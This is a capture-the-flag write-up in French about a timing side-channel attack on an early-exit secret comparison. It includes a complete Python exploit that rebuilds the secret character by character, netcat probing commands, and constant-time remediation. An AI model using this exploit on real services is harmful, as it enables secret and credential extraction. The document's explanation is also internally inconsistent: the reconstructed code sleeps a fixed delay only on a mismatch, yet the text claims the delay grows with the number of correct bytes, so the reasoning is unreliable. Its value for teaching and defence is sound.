# Side Channel

| Champ | Valeur |
|-------|--------|
| **Catégorie** | Hardware / Side-Channel |
| **Points** | 200 |
| **Difficulté** | HARD |
| **Auteur** | 610s |

## Description

Service demandant un secret. La comparaison s'arrête au **premier byte incorrect** et introduit un **délai mesurable** (`sleep`) à chaque erreur. Cette attaque par canal auxiliaire temporel permet de reconstruire le secret caractère par caractère.

## Concept clé

**Timing attack** sur une comparaison non-constante :

```python
# Code vulnérable (reconstitué)
import time

def check_secret(input_secret, real_secret):
    for i, (a, b) in enumerate(zip(input_secret, real_secret)):
        if a != b:
            time.sleep(0.1)   # délai proportionnel à la position
            return False
    return len(input_secret) == len(real_secret)
```

Pour la position `i`, si le byte est correct → la boucle continue. Si incorrect → le sleep s'exécute. Le temps de réponse est donc `i × 0.1s` pour un input avec les `i` premiers bytes corrects.

## Reconnaissance

```bash
nc ctf.ndh.local <PORT>
# Service : "Entrez le secret :"

# Mesurer les temps de réponse pour le premier caractère
time echo "a" | nc ctf.ndh.local <PORT>
time echo "b" | nc ctf.ndh.local <PORT>
# → un caractère prend systématiquement ~100ms de plus → c'est le premier byte correct
```

## Exploitation

```python
#!/usr/bin/env python3
"""
Exploit - Side Channel (NDH CTF)
Timing attack : reconstruction du secret caractère par caractère.
"""

import socket
import time
import statistics
import string

HOST    = 'ctf.ndh.local'
PORT    = 1337
CHARSET = string.printable[:96]   # ASCII printable
SECRET_MAX_LEN = 64
SAMPLES = 7   # mesures par guess (médiane pour robustesse statistique)
THRESHOLD = 0.08   # seuil de différence temporelle significative (secondes)

def measure_response(secret_guess: str) -> float:
    """Mesurer le temps de réponse pour un guess donné."""
    times = []
    for _ in range(SAMPLES):
        try:
            with socket.create_connection((HOST, PORT), timeout=10) as s:
                # Lire le prompt
                prompt = s.recv(1024)
                t0 = time.perf_counter()
                s.send((secret_guess + '\n').encode())
                resp = s.recv(1024)
                elapsed = time.perf_counter() - t0
                times.append(elapsed)
        except Exception:
            times.append(float('inf'))
    return statistics.median(times)

def timing_attack():
    """Reconstruire le secret par oracle temporel."""
    secret = ''
    print(f"[*] Timing attack - charset: {len(CHARSET)} chars, {SAMPLES} mesures/guess")
    print(f"[*] Seuil de détection : {THRESHOLD*1000:.0f}ms\n")

    for pos in range(SECRET_MAX_LEN):
        best_char  = None
        best_time  = 0.0
        times_map  = {}

        for char in CHARSET:
            guess = secret + char + 'x' * (SECRET_MAX_LEN - pos - 1)
            elapsed = measure_response(guess)
            times_map[char] = elapsed

        # Le caractère avec le temps maximum est probablement correct
        best_char = max(times_map, key=times_map.get)
        best_time = times_map[best_char]

        # Vérifier qu'il se détache statistiquement des autres
        sorted_times = sorted(times_map.values(), reverse=True)
        if len(sorted_times) > 1:
            gap = sorted_times[0] - sorted_times[1]
        else:
            gap = 0

        secret += best_char
        print(f"[+] Position {pos:2d} : '{best_char}' "
              f"[{best_time*1000:.1f}ms, gap={gap*1000:.1f}ms]")

        # Vérifier si le secret est complet (réponse différente)
        verify = measure_response(secret)
        verify_long = measure_response(secret + 'x' * (SECRET_MAX_LEN - pos - 1))
        if abs(verify - verify_long) < THRESHOLD / 2:
            # Pas de différence → le secret est peut-être complet
            full_check = measure_response(secret)
            print(f"\n[?] Secret potentiellement complet à position {pos}")
            break

    return secret

if __name__ == "__main__":
    secret = timing_attack()
    print(f"\n[*] Secret reconstruit : '{secret}'")

    # Vérification finale
    with socket.create_connection((HOST, PORT), timeout=10) as s:
        s.recv(1024)   # prompt
        s.send((secret + '\n').encode())
        resp = s.recv(1024).decode()
        print(f"[+] Réponse finale : {resp}")
        if 'NDH{' in resp:
            import re
            flag = re.search(r'NDH\{[^}]+\}', resp)
            print(f"[+] Flag : {flag.group()}")
```

### Optimisation : réduction du charset

```python
# Si le secret est probablement ASCII printable sans espaces
CHARSET_REDUCED = string.ascii_lowercase + string.digits + '_-{}'

# Ou utiliser une attaque par dictionnaire pour les premiers caractères
COMMON_STARTS = ['NDH{', 'flag', 'secret', 'pass']
for start in COMMON_STARTS:
    t = measure_response(start)
    print(f"'{start}' → {t*1000:.1f}ms")
```

## Remédiation

| Problème | Solution |
|----------|----------|
| Comparaison non-constante | Utiliser `hmac.compare_digest()` (Python) ou `CRYPTO_memcmp()` (C) - temps constant indépendamment de la correspondance |
| Sleep dans le chemin d'erreur | Ne jamais introduire de délai différentiel selon le contenu de la comparaison |
| Réponse différentielle | La réponse (succès/échec) doit prendre le même temps dans tous les cas |

```python
# ✅ Comparaison en temps constant
import hmac

def check_secret_safe(input_secret: str, real_secret: str) -> bool:
    # Prend exactement le même temps que l'input corresponde ou non
    return hmac.compare_digest(
        input_secret.encode(),
        real_secret.encode()
    )
```

## Outils utilisés

- Python 3 (`socket`, `statistics`, `time`)

## Flag

```text
NDH{...}
```
